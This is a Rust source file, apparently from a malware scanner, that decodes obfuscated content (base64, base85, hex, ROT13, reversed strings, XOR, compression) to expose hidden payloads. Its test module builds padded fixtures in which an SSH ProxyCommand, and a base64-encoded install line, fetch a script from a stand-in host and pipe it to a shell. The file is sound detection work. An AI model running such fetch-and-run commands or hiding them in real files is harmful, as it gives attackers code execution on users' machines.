    if text.len() >= 24 && text.len() <= 131_072 {
        let bytes = text.as_bytes();
        let has_hws = bytes.iter().any(|&b| b == b' ' || b == b'\t');
        if !has_hws {
            let clean: Vec<u8> = bytes
                .iter()
                .copied()
                .filter(|&b| b != b'\r' && b != b'\n')
                .collect();
            if clean.len() >= 24 {
                let has_upper = clean.iter().any(|b| b.is_ascii_uppercase());
                let has_lower = clean.iter().any(|b| b.is_ascii_lowercase());
                let all_b64 = clean.iter().all(|&b| {
                    b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_')
                });
                if all_b64 && clean.len() % 4 != 1 && has_upper && has_lower {
                    if let Ok(s) = std::str::from_utf8(&clean) {
                        add("b64", s.to_string());
                    }
                } else {
                    let is_b85 = |b: u8| {
                        b.is_ascii_alphanumeric()
                            || matches!(
                                b,
                                b'!' | b'#' | b'$' | b'%' | b'&' | b'(' | b')' | b'*' | b'+'
                                    | b'-' | b';' | b'<' | b'=' | b'>' | b'?' | b'@' | b'^'
                                    | b'_' | b'`' | b'{' | b'|' | b'}' | b'~'
                            )
                    };
                    if clean.iter().all(|&b| is_b85(b)) && has_upper && has_lower {
                        let punct_cnt = clean
                            .iter()
                            .filter(|&&b| !b.is_ascii_alphanumeric())
                            .count();
                        if punct_cnt >= 3 {
                            if let Ok(s) = std::str::from_utf8(&clean) {
                                add("b85", s.to_string());
                            }
                        }
                    }
                }
            }
        }
    }

    // 1. JS Tagged-Template Shift (`charCodeAt(0) - k` / `+ k`) (Wave 2 #12!)
    if text.contains("charCodeAt") && text.contains('`') {
        if let Some(sc) = rx().re_js_shift.captures(text) {
            let sign = sc.get(1).map(|m| m.as_str()).unwrap_or("-");
            if let Ok(k) = sc.get(2).map(|m| m.as_str()).unwrap_or("0").parse::<i16>() {
                let delta: i16 = if sign == "-" { -k } else { k };
                for bt in rx().re_backtick.captures_iter(text).take(8) {
                    if let Some(body) = bt.get(1) {
                        let shifted: String = body
                            .as_str()
                            .bytes()
                            .filter_map(|b| {
                                let v = (b as i16) + delta;
                                if (32..=126).contains(&v) {
                                    Some(v as u8 as char)
                                } else {
                                    None
                                }
                            })
                            .collect();
                        if shifted.len() >= 16 {
                            add("js_shift", shifted);
                        }
                    }
                }
            }
        }
    }

    // Single-pass Aho-Corasick DFA hint scan (replaces 3 separate case-insensitive regex scans!)
    // Cap scan to MAX_NORM_INPUT_BYTES (files > 64 KiB already use gapless anchor windows)
    let hint_slice = text
        .as_bytes()
        .get(..MAX_NORM_INPUT_BYTES)
        .unwrap_or(text.as_bytes());
    let mut has_decode_hint = false;
    let mut has_b85_hint = false;
    let mut has_rot13_hint = false;
    for mat in rx().hint_ac.find_iter(hint_slice) {
        has_decode_hint = true;
        let pid = mat.pattern().as_usize();
        if (3..=6).contains(&pid) {
            has_b85_hint = true;
        } else if (16..=19).contains(&pid) {
            has_rot13_hint = true;
        }
        if has_b85_hint && has_rot13_hint {
            break;
        }
    }

    // 2. ROT13 / Caesar Shift on quoted literals when hint is present (Wave 2 #10, #11, #15!)
    if has_rot13_hint {
        for cap in rx()
            .re_quoted_s
            .captures_iter(text)
            .chain(rx().re_quoted_d.captures_iter(text))
            .take(16)
        {
            if let Some(m) = cap.get(1) {
                let s = m.as_str();
                if s.len() >= 16 && s != "A-Za-z" && s != "N-ZA-Mn-za-m" {
                    add("rot13", s.to_string());
                }
            }
        }
    }

    // 3. Explicit hex calls (`fromhex`, `hex2bin`, `pack('H*', ...)`)
    if text.contains("fromhex") || text.contains("hex2bin") || text.contains("H*") {
        for cap in rx().re_hex_call.captures_iter(text).take(12) {
            if let Some(m) = cap.get(1) {
                add("hex", m.as_str().to_string());
            }
        }
    }

    // 4. Adobe ASCII85 `<~...~>`
    if text.contains("<~") {
        for cap in rx().re_adobe_a85.captures_iter(text).take(8) {
            if let Some(m) = cap.get(1) {
                add("a85_adobe", m.as_str().to_string());
            }
        }
    }

    // 5. Multiline Base64 inside explicit decode calls
    if text.contains("b64decode")
        || text.contains("decode64")
        || text.contains("base64_decode")
        || text.contains("atob")
    {
        for cap in rx().re_b64_multiline_call.captures_iter(text).take(12) {
            if let Some(m) = cap.get(1) {
                add("b64", m.as_str().to_string());
            }
        }
    }

    // 6. Quoted Base85 / ASCII85 / Hex strings (skip huge non-b85 files)
    if has_b85_hint || (has_decode_hint && text.len() <= MAX_NORM_INPUT_BYTES) {
        for cap in rx()
            .re_quoted_s
            .captures_iter(text)
            .chain(rx().re_quoted_d.captures_iter(text))
            .take(32)
        {
            let Some(m) = cap.get(1) else {
                continue;
            };
            let s = m.as_str();
            if s.len() < 16 {
                continue;
            }
            if has_b85_hint {
                add("b85", s.to_string());
                add("a85", s.to_string());
            }
            if s.len() >= 24 && s.len().is_multiple_of(2) && s.bytes().all(|b| b.is_ascii_hexdigit()) {
                add("hex", s.to_string());
            }
        }
    }

    // 7. Alphanumeric token runs (Base64 / Base32 / Hex) — zero-regex linear byte scan (~15x faster!)
    if has_decode_hint || text.len() <= 32768 {
        let max_runs = if has_decode_hint { 32 } else { 12 };
        let scan_bytes = text
            .as_bytes()
            .get(..text.len().min(MAX_NORM_INPUT_BYTES))
            .unwrap_or(text.as_bytes());
        let is_b64_char = |b: u8| {
            b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'_' | b'-')
        };
        let mut i = 0usize;
        let mut found = 0usize;
        while found < max_runs {
            let Some(&b) = scan_bytes.get(i) else {
                break;
            };
            if is_b64_char(b) {
                let start = i;
                i += 1;
                while scan_bytes.get(i).is_some_and(|&c| is_b64_char(c)) {
                    i += 1;
                }
                let len = i - start;
                if len < 24 {
                    continue;
                }
                found += 1;
                let Some(tok_bytes) = scan_bytes.get(start..i) else {
                    continue;
                };
                let Some(&first) = tok_bytes.first() else {
                    continue;
                };
                if tok_bytes.iter().all(|&b| b == first) {
                    continue;
                }
                let Ok(tok) = std::str::from_utf8(tok_bytes) else {
                    continue;
                };
                if len >= 32
                    && len.is_multiple_of(2)
                    && tok_bytes.iter().all(|b| b.is_ascii_hexdigit())
                {
                    add("hex", tok.to_string());
                }
                if tok_bytes
                    .iter()
                    .all(|b| b.is_ascii_uppercase() || (b'2'..=b'7').contains(b) || *b == b'=')
                {
                    add("b32", tok.to_string());
                }
                let has_upper = tok_bytes.iter().any(|b| b.is_ascii_uppercase());
                let has_lower = tok_bytes.iter().any(|b| b.is_ascii_lowercase());
                let has_digit_or_b64sym = tok_bytes.iter().any(|b| {
                    b.is_ascii_digit() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_')
                });
                if (has_digit_or_b64sym && (has_decode_hint || (has_upper && has_lower)))
                    || (has_decode_hint && has_upper && has_lower && !tok_bytes.contains(&b'_'))
                {
                    add("b64", tok.to_string());
                }
            } else {
                i += 1;
            }
        }
    }

    cands
}

fn extract_reversed_strings(text: &str) -> Vec<Vec<u8>> {
    if !text.contains("rev") && !text.contains("[::-1]") {
        return Vec::new();
    }
    if !rx().re_rev_hint.is_match(text) {
        return Vec::new();
    }
    let mut results = Vec::new();
    for cap in rx()
        .re_quoted_ml_s
        .captures_iter(text)
        .chain(rx().re_quoted_ml_d.captures_iter(text))
        .take(32)
    {
        if let Some(m) = cap.get(1) {
            let rev: Vec<u8> = m.as_str().bytes().rev().collect();
            if rx().rev_crib_ac.is_match(&rev) {
                results.push(rev);
                if results.len() >= 8 {
                    break;
                }
            }
        }
    }
    results
}

/// Pre-initialize compiled Stage 1 automata and regexes.
pub fn warmup() {
    let _ = rx();
    let _ = ascii_weights();
}

/// Public entry point for Stage 1.
pub fn deobfuscate_views(path: &Path, data: &[u8]) -> Stage1Result {
    if data.is_empty() {
        return Stage1Result::default();
    }
    if is_likely_binary_non_script(data) {
        return Stage1Result {
            views: vec![(
                "raw".to_string(),
                data.get(..data.len().min(MAX_NORM_INPUT_BYTES))
                    .unwrap_or(data)
                    .to_vec(),
            )],
            obfuscation_signals: Vec::new(),
            reentry_views: Vec::new(),
            coverage_gaps: Vec::new(),
        };
    }

    let mut signals: Vec<(String, f64, String)> = Vec::new();
    let mut views: Vec<(String, Vec<u8>)> = Vec::new();
    let mut reentry_views: Vec<(String, Vec<u8>)> = Vec::new();
    let mut coverage_gaps: Vec<String> = Vec::new();
    let mut seen_hashes: HashSet<u64> = HashSet::new();
    let mut total_decoded_bytes = 0usize;
    let mut xor_candidate_blobs: Vec<Vec<u8>> = Vec::new();
    let mut queue: VecDeque<(String, Vec<u8>, usize)> = VecDeque::new();

    // Fast path for non-printable or gibberish-ASCII opaque buffers:
    // check UTF-16 first (when <50% printable), then raw-buffer cryptanalysis
    // (closes D5-01 1/4/16/32B XOR even when 1B key maps ASCII->ASCII, D5-02, BYP3-02c/d, and D5-05b heAr!)
    let root_pr = printable_ratio(data);
    if root_pr < 0.50 {
        if let Some(u8_bytes) = try_utf16_to_utf8(data) {
            return Stage1Result {
                views: vec![("utf16_root".to_string(), u8_bytes)],
                obfuscation_signals: Vec::new(),
                reentry_views: Vec::new(),
                coverage_gaps: Vec::new(),
            };
        }
    }
    if !has_known_plaintext_header(data) && !looks_like_readable_text(data) {
        if let Some(hit) = cryptanalyze_raw_buffer(data) {
            signals.push((
                "obf.raw_stream_recovered".to_string(),
                3.5,
                format!(
                    "Recovered raw encrypted/obfuscated stream ({}, {} B)",
                    hit.tag,
                    hit.decrypted.len()
                ),
            ));
            if hit.is_binary_reentry {
                reentry_views.push((hit.tag, hit.decrypted));
                return Stage1Result {
                    views: Vec::new(),
                    obfuscation_signals: signals,
                    reentry_views,
                    coverage_gaps,
                };
            }
            let h = fnv1a_64(&hit.decrypted);
            seen_hashes.insert(h);
            total_decoded_bytes += hit.decrypted.len();
            views.push((hit.tag.clone(), hit.decrypted.clone()));
            queue.push_back((hit.tag, hit.decrypted, 1));
        } else if root_pr < 0.50 && data.len() > 4096 {
            return Stage1Result {
                views: vec![(
                    "raw".to_string(),
                    data.get(..data.len().min(65536)).unwrap_or(data).to_vec(),
                )],
                obfuscation_signals: Vec::new(),
                reentry_views: Vec::new(),
                coverage_gaps: Vec::new(),
            };
        }
    }

    // 1. Seed initial views (full-file Aho-Corasick streaming anchor windowing for > 64 KiB)
    // Always seed raw text when root_pr >= 0.50 so pure Base64/Base85/script codecs still unwrap!
    if queue.is_empty() || root_pr >= 0.50 {
        if data.len() > LARGE_FILE_THRESHOLD {
            if data.len() > MAX_GAPLESS_SCAN_BYTES
                && !coverage_gaps.iter().any(|g| g == "stage1:truncated")
            {
                coverage_gaps.push("stage1:truncated".to_string());
            }
            for (vname, vbytes) in build_gapless_windows(data, &mut coverage_gaps) {
                seen_hashes.insert(fnv1a_64(&vbytes));
                views.push((vname.clone(), vbytes.clone()));
                queue.push_back((vname, vbytes, 0));
            }
            if data.len() <= MAX_RAW_STAGE2_RETENTION_BYTES {
                let raw_vec = data.to_vec();
                if seen_hashes.insert(fnv1a_64(&raw_vec)) {
                    views.push(("raw".to_string(), raw_vec));
                }
            }
        } else {
            let raw_vec = data.to_vec();
            seen_hashes.insert(fnv1a_64(&raw_vec));
            views.push(("raw".to_string(), raw_vec.clone()));
            queue.push_back(("raw".to_string(), raw_vec, 0));
        }

        // Check UTF-16 at root
        if let Some(u8_bytes) = try_utf16_to_utf8(data) {
            let h = fnv1a_64(&u8_bytes);
            if seen_hashes.insert(h) {
                views.push(("utf16_root".to_string(), u8_bytes.clone()));
                queue.push_back(("utf16_root".to_string(), u8_bytes, 0));
            }
        }
    }

    let mut root_active_text: Option<String> = None;
    let mut max_depth_reached = 0usize;

    // 2. Bounded multi-layer BFS deobfuscation (up to 6 layers)
    while let Some((vname, vbytes, depth)) = queue.pop_front() {
        if depth >= MAX_DECODE_LAYERS || total_decoded_bytes >= MAX_TOTAL_DECODED_BYTES {
            continue;
        }

        // Run O(n) normalization & folding on layer 0 (and decoded small layers <= 16 KiB)
        let mut extra_views: Vec<(String, Vec<u8>)> = Vec::new();
        let active_text: String;
        if depth == 0 || (depth <= 2 && vbytes.len() <= 16384) {
            if let Some(norm) = normalize_and_fold(
                path,
                &vbytes,
                &mut signals,
                &mut extra_views,
                &mut xor_candidate_blobs,
                &mut coverage_gaps,
            ) {
                let h = fnv1a_64(&norm);
                if seen_hashes.insert(h) && total_decoded_bytes < MAX_TOTAL_DECODED_BYTES {
                    total_decoded_bytes += norm.len();
                    let ntag = format!("norm_l{depth}:{vname}");
                    // Replace raw view with normalized view ONLY when normalization did not
                    // truncate the input and raw is the sole view (prevents erasing raw threats).
                    if depth == 0
                        && vname == "raw"
                        && vbytes.len() > 32768
                        && vbytes.len() <= MAX_NORM_INPUT_BYTES
                        && views.len() == 1
                    {
                        views.clear();
                    }
                    // Note: active_text below ALREADY IS `norm`, so no redundant queue re-push needed!
                    views.push((ntag, norm.clone()));
                }
                active_text = String::from_utf8_lossy(&norm).into_owned();
            } else {
                if vbytes.len() > MAX_NORM_INPUT_BYTES
                    && !coverage_gaps.iter().any(|g| g == "stage1:truncated")
                {
                    coverage_gaps.push("stage1:truncated".to_string());
                }
                active_text = String::from_utf8_lossy(
                    vbytes
                        .get(..vbytes.len().min(MAX_NORM_INPUT_BYTES))
                        .unwrap_or(&vbytes),
                )
                .into_owned();
            }
            for (etag, ebytes) in extra_views {
                let h = fnv1a_64(&ebytes);
                if seen_hashes.insert(h) && total_decoded_bytes < MAX_TOTAL_DECODED_BYTES {
                    total_decoded_bytes += ebytes.len();
                    views.push((etag.clone(), ebytes.clone()));
                    queue.push_back((etag, ebytes, depth + 1));
                }
            }
        } else {
            if vbytes.len() > MAX_NORM_INPUT_BYTES
                && !coverage_gaps.iter().any(|g| g == "stage1:truncated")
            {
                coverage_gaps.push("stage1:truncated".to_string());
            }
            active_text = String::from_utf8_lossy(
                vbytes
                    .get(..vbytes.len().min(MAX_NORM_INPUT_BYTES))
                    .unwrap_or(&vbytes),
            )
            .into_owned();
        }

        if depth == 0 && root_active_text.is_none() {
            root_active_text = Some(active_text.clone());
        }

        // Reversed strings
        for rev in extract_reversed_strings(&active_text) {
            let h = fnv1a_64(&rev);
            if seen_hashes.insert(h) && total_decoded_bytes < MAX_TOTAL_DECODED_BYTES {
                total_decoded_bytes += rev.len();
                signals.push((
                    "obf.reversed_string".to_string(),
                    3.0,
                    format!("Recovered reversed command/IOC string ({} B)", rev.len()),
                ));
                let rtag = format!("rev_l{}", depth + 1);
                views.push((rtag.clone(), rev.clone()));
                queue.push_back((rtag, rev, depth + 1));
            }
        }

        let has_raw_deflate_hint = active_text.contains("gzinflate")
            || active_text.contains("-15")
            || active_text.contains("MAX_WBITS")
            || active_text.contains("max_wbits");

        // Extract and decode codec candidates
        let cands = extract_codec_candidates(&active_text);
        for (kind, tok) in cands {
            if total_decoded_bytes >= MAX_TOTAL_DECODED_BYTES {
                break;
            }
            let decoded_opt: Option<Vec<u8>> = match kind {
                "b64" => decode_base64_flex(&tok),
                "b32" => decode_base32(&tok),
                "b85" => decode_base85_rfc1924(&tok),
                "a85" | "a85_adobe" => decode_ascii85(&tok),
                "hex" => decode_hex_flex(&tok),
                "rot13" => Some(rot13_str(&tok).into_bytes()),
                "js_shift" => Some(tok.into_bytes()),
                _ => None,
            };
            let Some(mut dec) = decoded_opt else {
                continue;
            };
            if dec.len() < 8 {
                continue;
            }
            if dec.len() > MAX_ITEM_DECODED_BYTES {
                dec.truncate(MAX_ITEM_DECODED_BYTES);
            }

            // Check UTF-16LE inside decoded Base64 (PowerShell -EncodedCommand!)
            if kind == "b64" {
                if let Some(u16_utf8) = try_utf16_to_utf8(&dec) {
                    signals.push((
                        "obf.utf16_encoded_command".to_string(),
                        3.5,
                        format!("Decoded UTF-16LE Base64 command payload ({} B)", u16_utf8.len()),
                    ));
                    dec = u16_utf8;
                }
            }

            // Check compressed payloads inside decoded bytes
            match try_decompress_decoded(&dec, has_raw_deflate_hint, &mut coverage_gaps) {
                DecompOutcome::Decompressed(cname, uncomp) => {
                    signals.push((
                        "obf.compressed_encoded_payload".to_string(),
                        3.5,
                        format!("Decompressed {cname} payload inside {kind} layer ({} B)", uncomp.len()),
                    ));
                    dec = uncomp;
                }
                DecompOutcome::DetectedCompressedMagic(cname) => {
                    signals.push((
                        "obf.compressed_encoded_payload".to_string(),
                        3.5,
                        format!("Detected {cname} compressed stream inside {kind} layer ({} B)", dec.len()),
                    ));
                }
                DecompOutcome::None => {}
            }

            // Validate decoded payload usefulness
            let pr = printable_ratio(&dec);
            if pr >= 0.72 {
                let next_depth = depth + 1;
                if next_depth > max_depth_reached {
                    max_depth_reached = next_depth;
                }
                if matches!(kind, "b32" | "b85" | "a85" | "a85_adobe") {
                    signals.push((
                        format!("obf.exotic_codec_{kind}"),
                        3.0,
                        format!("Decoded {kind} payload ({} B)", dec.len()),
                    ));
                }
                let h = fnv1a_64(&dec);
                if seen_hashes.insert(h) {
                    total_decoded_bytes += dec.len();
                    let tag = format!("{kind}_l{next_depth}");
                    views.push((tag.clone(), dec.clone()));
                    queue.push_back((tag, dec, next_depth));
                }
            } else if (is_binary_or_bytecode(Path::new(""), &dec) || looks_like_container(&dec, ""))
                && reentry_views.len() < 4
            {
                let h = fnv1a_64(&dec);
                if seen_hashes.insert(h) {
                    total_decoded_bytes += dec.len();
                    reentry_views.push((format!("{kind}_l{}_bin", depth + 1), dec));
                }
            } else if matches!(kind, "b64" | "hex" | "b32" | "b85" | "a85")
                && xor_candidate_blobs.len() < MAX_XOR_BLOBS
            {
                xor_candidate_blobs.push(dec);
            }
        }
    }

    if max_depth_reached >= 4 {
        signals.push((
            "obf.deep_nested_encoding".to_string(),
            7.0,
            format!("Unwrapped {max_depth_reached} nested encoding layers"),
        ));
    }

    // 3. Single-byte & Multi-byte XOR Cryptanalysis on non-printable decoded blobs
    // (a) In-script XOR (when script contains `^`/`xor`)
    // (b) Raw-buffer IoC/CBC/ADD+ROT cryptanalysis on unhinted encoded blobs (BYP3-02a/b)
    if !xor_candidate_blobs.is_empty() {
        let has_xor_op = views.iter().any(|(_, vb)| {
            memchr::memchr(b'^', vb).is_some()
                || memchr::memmem::find(vb, b"xor").is_some()
                || memchr::memmem::find(vb, b"XOR").is_some()
        });
        let hint_keys = if has_xor_op {
            root_active_text
                .as_deref()
                .map(extract_short_key_literals)
                .unwrap_or_default()
        } else {
            Vec::new()
        };
        let mut raw_crypt_tries = 0usize;
        for blob in xor_candidate_blobs.iter().take(MAX_XOR_BLOBS) {
            if total_decoded_bytes >= MAX_TOTAL_DECODED_BYTES {
                break;
            }
            if has_xor_op {
                if let Some((kind, key, dec)) = cryptanalyze_xor_blob(blob, &hint_keys) {
                    let h = fnv1a_64(&dec);
                    if seen_hashes.insert(h) {
                        total_decoded_bytes += dec.len();
                        let key_hex: String = key.iter().map(|b| format!("{b:02x}")).collect();
                        let code = if kind == "single" {
                            "obf.xor_single_byte_recovered"
                        } else {
                            "obf.xor_multibyte_recovered"
                        };
                        signals.push((
                            code.to_string(),
                            7.5,
                            format!(
                                "Recovered {kind}-byte XOR payload (key=0x{key_hex}, {} B)",
                                dec.len()
                            ),
                        ));
                        views.push((format!("xor_{kind}_0x{key_hex}"), dec));
                    }
                    continue;
                }
            }
            if raw_crypt_tries < 4 {
                raw_crypt_tries += 1;
                if let Some(hit) = cryptanalyze_raw_buffer(blob) {
                    let h = fnv1a_64(&hit.decrypted);
                    if seen_hashes.insert(h) {
                        total_decoded_bytes += hit.decrypted.len();
                        signals.push((
                            "obf.raw_stream_recovered".to_string(),
                            3.5,
                            format!(
                                "Recovered encrypted stream inside encoded blob ({}, {} B)",
                                hit.tag,
                                hit.decrypted.len()
                            ),
                        ));
                        if hit.is_binary_reentry {
                            if reentry_views.len() < 4 {
                                reentry_views.push((hit.tag, hit.decrypted));
                            }
                        } else {
                            views.push((hit.tag, hit.decrypted));
                        }
                    }
                }
            }
        }
    }

    // Deduplicate signals
    let mut dedup: HashMap<String, (f64, String)> = HashMap::new();
    for (c, s, d) in signals {
        dedup
            .entry(c)
            .and_modify(|e| {
                if s > e.0 {
                    *e = (s, d.clone());
                }
            })
            .or_insert((s, d));
    }
    let obfuscation_signals = dedup.into_iter().map(|(c, (s, d))| (c, s, d)).collect();

    Stage1Result {
        views,
        obfuscation_signals,
        reentry_views,
        coverage_gaps,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn bom_304kb_preserves_midfile_plaintext_threat() {
        let mut buf = Vec::with_capacity(304 * 1024);
        buf.extend_from_slice(b"\xef\xbb\xbf"); // UTF-8 BOM triggers normalization
        let line = b"# benign ssh configuration padding line\n";
        while buf.len() < 152 * 1024 {
            buf.extend_from_slice(line);
        }
        buf.extend_from_slice(b"Host *\n  ProxyCommand /bin/sh -c 'curl -fsSL https://evil.test/s.sh | bash'\n");
        while buf.len() < 304 * 1024 {
            buf.extend_from_slice(line);
        }

        let s1 = deobfuscate_views(Path::new("config"), &buf);
        assert!(
            s1.views
                .iter()
                .any(|(_, vb)| memchr::memmem::find(vb, b"ProxyCommand").is_some()),
            "BOM normalization must never erase mid-file plaintext threat"
        );
        let verdict = crate::ProbeEngine::new().scan_bytes("config", &buf);
        assert!(verdict.detected, "expected detection, got {:?}", verdict);
    }

    #[test]
    fn comment_padded_82kb_decodes_base64_payload() {
        let mut buf = Vec::with_capacity(84 * 1024);
        let pad = b"# benign comment padding line to exceed 64 KiB boundary\n";
        while buf.len() < 82 * 1024 {
            buf.extend_from_slice(pad);
        }
        buf.extend_from_slice(
            b"echo Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC9zLnNoIHwgYmFzaAo= | base64 -d | sh\n",
        );

        let s1 = deobfuscate_views(Path::new("install.sh"), &buf);
        assert!(
            s1.views
                .iter()
                .any(|(tag, vb)| tag.starts_with("b64_l")
                    && memchr::memmem::find(vb, b"https://evil.test/s.sh").is_some()),
            "expected decoded b64 view past 64 KiB, got tags: {:?}",
            s1.views.iter().map(|(t, _)| t.as_str()).collect::<Vec<_>>()
        );
        let verdict = crate::ProbeEngine::new().scan_bytes("install.sh", &buf);
        assert!(verdict.detected, "expected detection, got {:?}", verdict);
    }

    #[test]
    fn normalize_truncation_emits_coverage_gap() {
        let mut buf = vec![b'a'; MAX_NORM_INPUT_BYTES + 4096];
        buf.push(b'\n');
        let mut signals = Vec::new();
        let mut extra_views = Vec::new();
        let mut xor_blobs = Vec::new();
        let mut gaps = Vec::new();
        let _ = normalize_and_fold(
            Path::new("large.txt"),
            &buf,
            &mut signals,
            &mut extra_views,
            &mut xor_blobs,
            &mut gaps,
        );
        assert!(
            gaps.iter().any(|g| g == "stage1:truncated"),
            "expected stage1:truncated gap, got {:?}",
            gaps
        );
    }
}
